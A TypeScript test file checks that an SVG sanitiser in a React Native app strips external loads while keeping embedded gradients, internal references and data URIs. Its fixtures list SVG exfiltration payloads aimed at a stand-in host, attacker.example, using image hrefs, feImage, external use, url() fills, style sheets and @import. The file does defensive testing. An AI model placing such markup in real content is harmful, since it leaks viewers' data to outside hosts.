import type { XmlAST } from "react-native-svg";
import { describe, expect, it, vi } from "vite-plus/test";

import { avalonSealSvg } from "./avalonSvgSeal";

// The library's own XML parser, without the native drawing components it hands the tree to.
vi.mock("react-native-svg/src/xmlTags", () => ({ tags: {} }));
vi.mock("react-native-svg/src/utils/fetchData", () => ({ fetchText: () => null }));
// Through a name, so type checking reads the package's published types, not its source.
const XML_PARSER = "react-native-svg/src/xml";
const { parse } = (await import(/* @vite-ignore */ XML_PARSER)) as Pick<
  typeof import("react-native-svg"),
  "parse"
>;

/** The tree the phone would draw, sealed, as plain data. */
function sealed(svg: string) {
  const plain = (node: XmlAST): unknown => ({
    tag: node.tag,
    props: node.props,
    children: node.children.map((child) => (typeof child === "string" ? child : plain(child))),
  });
  let drawn = "";
  // Read inside the middleware: the parser turns the tree into elements right after.
  parse(svg, (root: XmlAST) => {
    drawn = JSON.stringify(plain(avalonSealSvg(root)));
    return root;
  });
  return drawn;
}

const svg = (body: string) =>
  `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10">${body}</svg>`;

describe("an SVG picture on the phone loads nothing from outside", () => {
  it.each([
    [
      "an <image href>",
      '<image href="https://attacker.example/p.png?d=secret" width="10" height="10"/>',
    ],
    ["an <image xlink:href>", '<image xlink:href="https:/attacker.example/p.png?d=secret"/>'],
    ["a backslash host", '<image href="\\\\attacker.example/p.png?d=secret"/>'],
    ["an <feImage>", '<filter id="f"><feImage href="//attacker.example/f.png?d=secret"/></filter>'],
    ["a <use> of an outside file", '<use href="https://attacker.example/s.svg#a"/>'],
    ["a fill url()", '<rect width="10" height="10" fill="url(https://attacker.example/g.svg#p)"/>'],
    [
      "a style url()",
      '<rect width="10" height="10" style="fill: url(\'https://attacker.example/s.png?d=secret\')"/>',
    ],
    [
      "a <style> sheet",
      "<style>rect { fill: url(https://attacker.example/c.png?d=secret) }</style>",
    ],
    ["an @import", "<style>@import 'https://attacker.example/i.css?d=secret';</style>"],
  ])("%s is dropped", (_name, body) => {
    expect(sealed(svg(body))).not.toMatch(/attacker\.example/);
  });

  it("keeps what is embedded or in the picture itself", () => {
    const out = sealed(
      svg(
        '<defs><linearGradient id="g"><stop offset="0" stop-color="red"/></linearGradient></defs>' +
          '<rect id="r" width="10" height="10" fill="url(#g)"/><use href="#r"/>' +
          '<image href="data:image/png;base64,iVBORw0KGgo=" width="1" height="1"/>',
      ),
    );
    expect(out).toContain('"fill":"url(#g)"');
    expect(out).toContain('"href":"#r"');
    expect(out).toContain('"href":"data:image/png;base64,iVBORw0KGgo="');
  });
});
